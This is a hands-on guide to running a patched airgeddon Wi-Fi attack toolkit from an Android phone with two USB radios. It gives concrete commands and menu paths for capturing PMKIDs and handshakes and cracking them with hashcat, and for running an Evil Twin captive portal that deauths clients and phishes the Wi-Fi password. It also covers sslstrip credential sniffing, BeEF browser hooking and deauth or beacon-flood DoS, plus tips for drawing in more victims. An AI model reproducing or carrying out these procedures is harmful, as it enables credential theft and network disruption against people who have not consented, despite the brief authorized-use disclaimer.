# Complete usage guide

A practical, end-to-end guide for this patched airgeddon on an Android phone
with two USB radios.

> **Authorized use only.** Use it on networks you own or have written
> permission to test. Everything below was validated on our own hardware.

## What "getting the password" means here

There are three realistic paths. Pick according to the target:

| Path | Needs a client? | Needs the handshake? | Time | Where the password appears |
|---|---|---|---|---|
| **A. PMKID** | no | no | minutes + crack time | `hashcat` output |
| **B. Handshake + offline crack** | yes (once) | — | capture: minutes; crack: hours | `aircrack-ng` / `hashcat` output |
| **C. Evil Twin captive portal** | yes (to type it) | **yes** | minutes | airgeddon window + log file |

Path C is the "live password" path: the victim types the password into your
portal and airgeddon validates it against the handshake you captured in Path B.
That validation is why Path B comes first.

Paths A and B only give you a hash to crack offline. On a phone CPU that is
slow, so a good wordlist and a target with a weak password matter more than
raw speed.

---

## 1. Ten-minute checklist before any attack

Run these from a shell (not inside airgeddon):

```sh
# 1. both radios present and named
usbwlan status

# 2. link speed (12 Mb/s = brownout, monitor TX will die)
usbwlan speed

# 3. real injection proof (not aireplay --test)
usbwlan verify-tx wifi2 6 10      # DWA-185
usbwlan verify-tx wifi1 6 10      # MT7601U

# 4. internet (needed for sslstrip/BeEF; not for the portal itself)
ip route get 8.8.8.8
```

Expected:

```
usbwlan0  rtl88x2bu   managed   DWA-185   2.4 + 5 GHz
usbwlan1  mt7601u     managed   MT7601U   2.4 GHz
```

Hardware rules that decide success more than any setting:

* **Battery above 50 %.** The two dongles pull a lot; a low battery has shut
  this phone down mid-test before.
* **Powered hub.** Two dongles on an unpowered OTG cable brown out.
* **Port matters.** On the GL850G hub used here, port 2-1.2 was flaky
  (12 Mb/s, disappearing netdev). 2-1.3 is stable.
* **Do not put a monitor VIF on the DWA while it injects** — injection dies.
  The patches respect this; do not do it by hand either.

---

## 2. Launch and menus

```sh
DISPLAY=:1 airgeddon-phone twin2     # 2.4 GHz dual-radio session (recommended)
DISPLAY=:1 airgeddon-phone twin5     # 5 GHz session
DISPLAY=:1 airgeddon-phone capture   # capture-oriented
DISPLAY=:1 airgeddon-phone setup     # dry run: capability matrix only
```

The launcher loads both stacks in the safe order
(`cfg80211 → mac80211 → mt7601u → 88x2bu`), leaves both adapters **managed**,
and starts airgeddon. Airgeddon refuses an interface that is already in
monitor mode, which is why the launcher does not leave one there.

### Main menu

```
1  Select another network interface
2  Put interface in monitor mode
3  Put interface in managed mode
4  DoS attacks menu
5  Handshake/PMKID/Decloaking tools menu
6  Offline WPA/WPA2 decrypt menu
7  Evil Twin attacks menu
8  WPS attacks menu
9  WEP attacks menu
10 Enterprise attacks menu
11 WPA3 attacks menu
12 About & Credits
13 Options and language menu
0  Exit
```

### Evil Twin menu (7)

```
5  Evil Twin attack just AP
6  Evil Twin AP attack with sniffing                (ettercap)
7  Evil Twin AP attack with sniffing + bettercap-sslstrip2
8  Evil Twin AP attack with sniffing + bettercap-sslstrip2/BeEF
9  Evil Twin AP attack with captive portal          (monitor mode needed)
```

### Handshake menu (5)

```
5  Capture PMKID
6  Capture handshake
7  Clean handshake file
8  Decloak (deauth)
9  Decloak (dictionary)
```

### DoS menu (4)

```
5  Deauth / disassoc amok (mdk4)
6  Deauth aireplay
7  Auth DoS
8  Beacon flood
9  WIDS/WIPS/WDS confusion
10 Michael shutdown (TKIP)
```

### Selecting an interface

The list numbers depend on what the kernel enumerated, so **pick by name**:

* `usbwlan1` → `mt7601u` → MT7601U (2.4 GHz, full TX)
* `usbwlan0` → `rtl88x2bu` → DWA-185 (2.4 + 5 GHz)
* `rmnet_data1` → cellular internet

`usbwlan status` prints the driver next to each name if you are unsure.

---

## 3. Path A — PMKID (no client needed)

Best when the AP leaks PMKID (many consumer routers do).

1. Launch `airgeddon-phone twin2`.
2. `1` select **usbwlan1** (MT7601U).
3. `2` put it in monitor mode.
4. `5` handshake tools → `5` capture PMKID.
5. Airgeddon scans; pick the target AP by number.
6. It waits for a PMKID. When found: `PMKID captured`.
7. File: `/root/pmkid-<BSSID>.cap`.
8. Convert and crack:

```sh
hcxpcapngtool -o /root/pmkid.22000 /root/pmkid-<BSSID>.cap
gunzip -c /usr/share/wordlists/rockyou.txt.gz > /tmp/rockyou.txt
hashcat -m 22000 -D 1 /root/pmkid.22000 /tmp/rockyou.txt
hashcat -m 22000 --show /root/pmkid.22000
```

`-D 1` forces CPU (there is no GPU in the chroot). Start with rockyou; if it
misses, try rules (`-r /usr/share/hashcat/rules/best64.rule`).

---

## 4. Path B — 4-way handshake (needed for Path C)

The target must have **at least one connected client** at capture time.

1. Launch `airgeddon-phone twin2`.
2. `1` select **usbwlan1** (MT7601U) → `2` monitor mode.
3. `5` handshake tools → `6` capture handshake.
4. Airgeddon scans and shows APs. Pick the target by number.
   Note the **channel** and whether a client (`STATION`) is listed.
5. When asked to send deauth to speed it up: **yes**, method `2` (aireplay).
   The MT7601U transmits and captures on the same radio; that is proven here.
6. Wait for `WPA handshake: <BSSID>` in the capture window.
7. Airgeddon offers to save/clean the file. Result:
   `/root/handshake-<BSSID>.cap`.
8. Verify it really contains a handshake:

```sh
aircrack-ng /root/handshake-<BSSID>.cap
# look for: 1 handshake
```

9. Crack offline:

```sh
aircrack-ng -w /tmp/rockyou.txt -b <BSSID> /root/handshake-<BSSID>.cap
# or
hcxpcapngtool -o /root/hs.22000 /root/handshake-<BSSID>.cap
hashcat -m 22000 -D 1 /root/hs.22000 /tmp/rockyou.txt
```

If the AP has no clients, wait for one, or use Path A / Path C.

---

## 5. Path C — Evil Twin captive portal (live password)

This is the path that ends with a password typed by a human. It needs the
handshake from Path B so airgeddon can verify the password.

### Roles (automatic)

* **DWA-185 (`usbwlan0`)** runs the fake AP — 2.4 or 5 GHz, hostapd, DHCP,
  lighttpd portal.
* **MT7601U (`usbwlan1`)** sends the deauth that pushes clients off the real AP.

If you start from the DWA, airgeddon swaps the roles for Auth DoS and prints a
notice. For the captive portal it is the DWA that must run the AP.

### Step by step

1. **Have the handshake.** `/root/handshake-<BSSID>.cap` must exist and contain
   a handshake (`aircrack-ng` says `1 handshake`). Without it the portal cannot
   validate anything.
2. Launch `airgeddon-phone twin2`.
3. `1` select **usbwlan1** (MT7601U). `2` monitor mode.
4. `7` Evil Twin attacks menu → `9` captive portal.
5. Airgeddon scans. Pick the target AP **whose handshake you have**, by number.
6. It asks for the handshake file. The session already has
   `/root/handshake-<BSSID>.cap`; accept it (`y`).
7. Choose the **portal language / template** when asked (English is fine).
8. Deauth menu: `2` (aireplay). The patch sends this from the secondary radio.
9. `DoS pursuit mode`: **y**. This keeps deauthing so clients stay on your AP.
10. Secondary interface: **autoselect** → picks `usbwlan0` (DWA-185).
11. Internet interface: `rmnet_data1` (cellular). The portal itself does not
    need internet, but the check must pass.
12. Start. Wait for:

```
usbwlan0: AP-ENABLED
```

and a control window (titled **Control**) with the attempts counter.

### What the victim sees

* Their network drops (deauth) and a network with the **same SSID** is the
  strongest one, so the phone/laptop reconnects to you.
* DHCP hands out an address on `192.169.1.0/24`.
* Android/iOS/macOS/Windows captive-portal detection opens the portal page
  automatically; otherwise any HTTP URL redirects to it.
* The page asks for the Wi-Fi password ("to continue / reconnect").

### What you see

* Control window: connection state, online time, **attempts**.
* Wrong password → the page says the password is incorrect and the attempt
  counter goes up (verified on this phone).
* Correct password → shown in the control window and appended to
  `/root/evil_twin_captive_portal_password-<ESSID>.txt`.

### If nobody connects

* Get closer to the target / raise the fake AP's signal (DWA at 16 dBm on
  2.4 GHz, 13 dBm on 5 GHz).
* Make sure DoS pursuit is running — without deauth, clients stay on the real AP.
* 5 GHz clients only come to a 5 GHz fake AP: use `twin5` when the target is 5 GHz.
* Phones that already saved the real network may silently prefer it; keep the
  deauth running.
* If the target uses WPA3/SAE or 802.11w (PMF), deauth may not work — the
  portal still works for clients that roam to you, but expect fewer victims.

### Stop cleanly

1. Press **Enter in the airgeddon window** when it says "Press [Enter] to stop".
2. Main menu `0`, then `0` again.
3. Answer **n** to "preserve monitor mode".
4. Check: `usbwlan status` should show both adapters `managed`.

If something is left behind:

```sh
usbwlan managed --wifi1
usbwlan managed --wifi2
```

---

## 6. Path D — credential sniffing (bettercap + sslstrip2)

Use when you want web logins, not the Wi-Fi password.

1. `airgeddon-phone twin2` → `1` usbwlan1 → `2` monitor.
2. `7` Evil Twin → `7` bettercap-sslstrip2.
3. Target AP → handshake (optional here) → deauth `2` → DoS pursuit `y` →
   secondary autoselect → internet `rmnet_data1`.
4. Wait for the **"Sniffer+Bettercap-Sslstrip2"** window and
   `http.proxy on` on `192.169.1.1:8080`.
5. Credentials appear in the bettercap window as victims browse HTTP or
   accept the fake certificate.

The patch adds `-gateway-override` and a pinned `ip neigh` entry; without them
bettercap's proxy refuses to start on this chroot. Teardown removes the neigh.

## 7. Path E — BeEF (browser exploitation)

Same as Path D but menu `8`. BeEF runs on `:3000` (UI) and `:8080` (hook).
The hook is injected into proxied pages; hooked browsers appear in the BeEF UI
(`beef` / `airgeddon`). 303 modules are available.

---

## 8. DoS attacks

Menu `4`. All of them need monitor mode first.

| Option | What it does | Radio it runs on |
|---|---|---|
| 5 mdk4 deauth amok | deauth/disassoc every client it sees traffic from | DWA (broadcast) or MT |
| 6 aireplay deauth | endless broadcast deauth | DWA (broadcast) |
| 7 Auth DoS | floods authentication frames at the AP | **auto-switch to MT** |
| 8 beacon flood | fake SSIDs everywhere | DWA |
| 9 WDS confusion | WDS/BSSID confusion | DWA |
| 10 Michael shutdown | TKIP Michael countermeasure (old TKIP APs only) | DWA |

Auth DoS prints:

```
[i] Unicast management TX needed: using usbwlan1 instead of usbwlan0 for this attack.
```

That is expected: the DWA driver drops unicast management TX.

`mdk4 d` (option 5) only sends when it sees client traffic. A zero packet
counter with no clients is normal, not a failure. Use `usbwlan verify-tx` to
test injection.

---

## 9. Radio roles cheat sheet

| Task | DWA-185 (usbwlan0) | MT7601U (usbwlan1) |
|---|---|---|
| Fake AP 2.4 GHz | yes | yes |
| Fake AP 5 GHz | yes | no |
| Monitor / capture | yes | yes |
| Broadcast deauth | yes | yes |
| Unicast mgmt (Auth DoS, directed deauth) | **no** | yes |
| Client (connect to an AP) | **no** | yes |
| Injection proof | `verify-tx wifi2` | `verify-tx wifi1` |

The DWA cannot be a client because association needs a unicast auth frame the
driver never transmits. If you need a client radio, it is the MT7601U.

---

## 10. Files and artifacts

| File | Content |
|---|---|
| `/root/handshake-<BSSID>.cap` | captured 4-way handshake |
| `/root/pmkid-<BSSID>.cap` | captured PMKID |
| `/root/evil_twin_captive_portal_password-<ESSID>.txt` | portal attempts + captured password |
| `/tmp/<airgeddon tmpdir>/` | per-run logs, hostapd/dhcpd/lighttpd output |
| `/root/.airgeddonrc` | airgeddon options |

---

## 11. Troubleshooting

| Symptom | Fix |
|---|---|
| "Non wifi adapter" when selecting | `airgeddon-phone setup` regenerates the `airmon-ng` shim |
| Evil Twin deauth does nothing | a monitor VIF was created on the injecting radio; run the patched `airgeddon.sh` and never add VIFs by hand |
| Portal never appears for the victim | DHCP/lighttpd not up; check the tmpdir logs, and that the client actually got `192.169.1.x` |
| "The password is incorrect" for the real password | the handshake is missing or from another BSSID; recapture (Path B) |
| bettercap proxy refuses to start | `-gateway-override` + `ip neigh` pin missing (patched; check you run this build) |
| ettercap dies with gconv errors | `chmod 755` the gconv dirs and `644` the files |
| BeEF 404 on `127.0.0.1` | subnet guard; use the hooking subnet `192.169.1.0/24` |
| Adapter stuck in monitor | `usbwlan managed --wifi1` / `--wifi2` |
| Both adapters `unavailable` in nmcli | `usbwlan managed --wifi1` restarts the NM supplicant |
| Phone reboots under load | battery/hub: charge, use a powered hub |

---

## 12. Tuning for a successful capture

* **Distance beats power.** The fake AP must be stronger than the real one at
  the victim's position.
* **Same band.** A 5 GHz client will not join a 2.4 GHz fake AP.
* **Same SSID, same security type.** WPA2-PSK target → WPA2 fake AP.
* **Keep DoS pursuit on** for the whole portal session.
* **One target at a time.** Multiple fake SSIDs confuse clients.
* **Test the portal yourself first** with your own phone: connect, open
  `http://192.169.1.1`, confirm the page loads and a wrong password is
  rejected. If that works, the victim side will too.
* **Wordlist first, portal second.** If rockyou cracks the handshake in
  minutes, you are done without touching the target's clients.
